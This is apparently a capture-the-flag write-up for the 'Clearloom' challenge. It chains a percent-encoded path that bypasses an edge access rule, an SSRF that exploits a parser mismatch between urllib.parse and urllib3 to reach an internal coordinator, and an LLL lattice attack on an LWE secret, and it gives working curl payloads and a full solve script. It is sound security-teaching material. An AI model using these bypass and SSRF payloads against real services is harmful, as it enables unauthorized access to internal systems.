# Clearloom

## Summary

flag sits sealed with ChaCha20-Poly1305, key and nonce both out of HKDF over a ternary LWE secret s. the coordinator hands the bundle (A, b, sealed_flag) to the "operator console" only, and getting there means an edge bypass, an SSRF to the internal coordinator, then a lattice reduction on what comes back

```python
def _key_nonce(s: list[int]) -> tuple[bytes, bytes]:
    material = HKDF(
        algorithm=SHA256(), length=44, salt=None, info=b"clearloom-attest-seal-v1"
    ).derive(serialize(s))
    return material[:32], material[32:44]
```

handout = the app only (server.py, validate.py, attest_seal.py)

## Code analysis

first route i went to read was the operator import, because it talks to an url of my choice and none of the others do

```python
# Operator attestation batch-import feature
#   Authorization for the operator area is enforced at the edge (path-scoped rule
#   guarding the operator routes); this handler requires an authenticated session.
@app.post("/api/v2/operator/attestations/import")
@require_session
def operator_import():
```

no role check in the app, any advertiser session goes, the comment leaves the whole job to a path rule somewhere in the edge. behind the edge sits gunicorn, which percent-decodes the path before Flask routes it. what if the edge compares the raw path? `/api/v2/%6fperator/...` wouldn't be "operator" for the edge, and for Flask it would

past that, the handler checks the url and posts my json to it from the server

```python
def validate_registry_url(url: str) -> tuple[bool, str]:
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https"):
        return False, "unsupported_scheme"
    host = parsed.hostname
    if not host:
        return False, "no_host"
    if host not in REGISTRY_ALLOWLIST:
        return False, "target_not_allowed"
    return True, host


def fetch_registry(url: str, payload) -> dict:
    resp = requests.post(
        url,
        json=payload,
        timeout=FETCH_TIMEOUT,
        allow_redirects=False,
        headers={"Accept": "application/json"},
    )
```

check with urllib.parse, request with requests, and requests parses with urllib3. two parsers. urllib.parse only ends the netloc at `/ ? #` and takes the hostname after the last `@`, urllib3 also stops the authority at a backslash, and it drops the dot segments of an http path, which means a `/../` after the fake host puts back the path i want

same url through the three of them, requests 2.32.3 and urllib3 2.3.0 like in the requirements

```bash
~ ❯ python3 -c '
from urllib.parse import urlparse
from urllib3.util import parse_url
import requests
u = "http://coord:8002\\@registry.clearloom-attest.example/../reconcile"
print(urlparse(u).hostname)
print(parse_url(u))
print(requests.Request("POST", u).prepare().url)'
registry.clearloom-attest.example
http://coord:8002/reconcile
http://coord:8002/reconcile
```

allowlisted host for the check, coord:8002 /reconcile for requests (`http://coord:8002` is the COORD_URL default in server.py), and the request lands on whatever path comes after `/../`, query kept

## Exploitation

edge first. plain `/operator/` gets a 403 that doesn't come from gunicorn, the encoded path goes straight into the app

```bash
~ ❯ curl -si -X POST -H 'Content-Type: application/json' -d '{}' http://136.71.2.216:7000/api/v2/operator/attestations/import
HTTP/1.1 403 FORBIDDEN
Content-Type: application/json
Content-Length: 21
Connection: close

{"error":"forbidden"}
~ ❯ curl -si -X POST -H 'Content-Type: application/json' -d '{}' 'http://136.71.2.216:7000/api/v2/%6fperator/attestations/import'
HTTP/1.1 401 UNAUTHORIZED
Server: gunicorn
Date: Sun, 20 Dec 2026 05:37:21 GMT
Connection: close
Content-Type: application/json
Content-Length: 36

{"error":"authentication_required"}
```

401 from Flask = it reached operator_import and only wants a session now, any advertiser account will do

now the coordinator. /aggregate is all i know of it (create_job calls it), it answers through the SSRF and echoes back any mode without checking it. where's the bundle though? coord 404 is `{"error":"not_found"}`, a GET-only route answers 405 (/healthz), each guess is a yes or no. validate.py calls the body a "reconcile payload", so /reconcile, and that one talks

```json
"supported_modes": {
  "profiles": ["ledger_delta", "bucket_rollup", "noised_summary", "dp_histogram"],
  "verbose": {
    "field": "mode",
    "mode": "attestation_verify",
    "note": "attestation verification; emits the registry attestation bundle. Not selectable via reconcile_profile."
  }
}
```

not a profile, `mode` goes straight in the payload. `{"mode":"attestation_verify"}` alone gets `subject_required` back, add any subject and out comes the bundle: n=100, m=130, q=1048583, e_bound=16, scheme lwe, A 130x100, b, sealed_flag

two fake flags on the way. the bundle response carries `_audit.benchmark_ref` = `flag{not_here_keep_reducing}` plus a note telling me to submit the continuation token to /api/v2/registry/continue, and on the front that route does exist (it's nowhere in the handout server.py) and hands out another one

```bash
~ ❯ curl -s -b jar.txt -X POST -H 'Content-Type: application/json' -d '{"continuation_token":"fef3e087877bc8bf0c6a"}' http://136.71.2.216:7000/api/v2/registry/continue
{"benchmark":"flag{audit_trail_is_not_the_benchmark}","next":"no_further_action_required","status":"audit_trail_finalized"}
```

neither is the flag, the first one is the hint, keep reducing

could i make it cheaper? `e_bound`, `noise`, `sigma`, `epsilon` and `m` in the payload get ignored (same A, b, ct), and another subject brings another A, b and another ct, so another secret, no extra samples for the same s. too bad, subject "x" is the one to break

on to the seal. b = A s + e mod q with s in {-1,0,1}^100 and |e| <= 16, q around 2^20, small enough for a primal attack. Bai-Galbraith embedding on the 130 samples

```text
[ w_s*I_n   A^T      0 ]
[   0       q*I_m    0 ]
[   0       b^T      t ]
```

target = the short vector (w_s s, -e, -t), w_s = round(sigma_e / sigma_s) = 12 so s and e weigh the same, t = 10, dimension 231. plain LLL (fpylll) is enough, it already drops the vector in the basis, and unseal() tells me when i have it, the AEAD tag only verifies with the right s

## Steps to reproduce

1. register, log in, any advertiser

```bash
~ ❯ curl -s -c jar.txt -X POST -H 'Content-Type: application/json' -d '{"username":"miau_cl","password":"Loomclear2026!"}' http://136.71.2.216:7000/api/v2/register
{"display_name":"miau_cl","id":"5982bffd-e2e8-4c97-b76a-8bdda3cd59de","username":"miau_cl"}
~ ❯ curl -s -c jar.txt -b jar.txt -X POST -H 'Content-Type: application/json' -d '{"username":"miau_cl","password":"Loomclear2026!"}' http://136.71.2.216:7000/api/v2/login
{"status":"ok"}
```

2. same body `{}` on both paths with the session, edge 403 on `/operator/`, the app on the encoded one (url_required = inside operator_import)

![edge 403 vs app 400](img/clearloom/screen1.png)

3. SSRF to coord /reconcile with an empty payload, the hidden mode shows up

```bash
~ ❯ curl -s -b jar.txt -X POST -H 'Content-Type: application/json' -d '{"url":"http://coord:8002\\@registry.clearloom-attest.example/../reconcile","payload":{}}' 'http://136.71.2.216:7000/api/v2/%6fperator/attestations/import'
```

![reconcile leaks attestation_verify](img/clearloom/screen2.png)

4. the bundle, full json kept

```bash
~ ❯ curl -s -b jar.txt -X POST -H 'Content-Type: application/json' -d '{"url":"http://coord:8002\\@registry.clearloom-attest.example/../reconcile","payload":{"mode":"attestation_verify","subject":"x"}}' 'http://136.71.2.216:7000/api/v2/%6fperator/attestations/import' > resp.json
~ ❯ jq '.registry_response.registry_response.attestation_bundle' resp.json > bundle.json
```

![attestation bundle and the decoy](img/clearloom/screen3.png)

5. primal attack on the bundle, then unseal. `solve.py` sits next to `attest_seal.py` from the handout, fpylll for the LLL

```python
import json, sys
from fpylll import IntegerMatrix, LLL
from attest_seal import unseal

d = json.load(open(sys.argv[1]))
A, b, q, n, m = d["A"], d["b"], d["q"], d["n"], d["m"]
ct, tag = d["sealed_flag"]["ct"], d["sealed_flag"]["tag"]

ws, t = 12, 10
dim = n + m + 1
B = IntegerMatrix(dim, dim)
for i in range(n):
    B[i, i] = ws
    for j in range(m):
        B[i, n + j] = A[j][i] % q
for j in range(m):
    B[n + j, n + j] = q
    B[dim - 1, n + j] = b[j] % q
B[dim - 1, dim - 1] = t

LLL.reduction(B)

for i in range(dim):
    r = B[i]
    if abs(r[dim - 1]) != t or any(r[k] % ws for k in range(n)):
        continue
    sg = 1 if r[dim - 1] == -t else -1
    s = [sg * r[k] // ws for k in range(n)]
    if any(x not in (-1, 0, 1) for x in s):
        continue
    flag = unseal(s, ct, tag)
    if flag:
        e = [(bi - sum(x * y for x, y in zip(row, s))) % q for row, bi in zip(A, b)]
        e = [x - q if x > q // 2 else x for x in e]
        print("s =", s)
        print("max |e| =", max(map(abs, e)))
        print(flag.decode())
        break
```

```bash
~ ❯ python solve.py bundle.json
s = [-1, -1, -1, -1, 1, -1, 0, -1, 1, 1, -1, 0, 0, 1, -1, 1, 0, 1, 0, -1, 0, -1, 1, 0, 0, -1, 0, 0, 0, -1, 1, -1, 1, 1, 1, 0, -1, 1, -1, 1, 0, -1, -1, -1, -1, -1, -1, 1, -1, -1, -1, 0, -1, 0, -1, 0, -1, -1, -1, 1, -1, 1, 0, -1, 0, 1, 1, -1, -1, 1, 0, 0, -1, 1, -1, -1, -1, -1, 1, 1, 0, 0, 0, -1, -1, 1, 0, 1, 1, -1, 0, -1, -1, 1, 1, 0, -1, 0, 1, 0]
max |e| = 16
flag{...}
```

max |e| lands on 16, the e_bound of the bundle, and `unseal(s, ct, tag)` from attest_seal.py gives the flag back
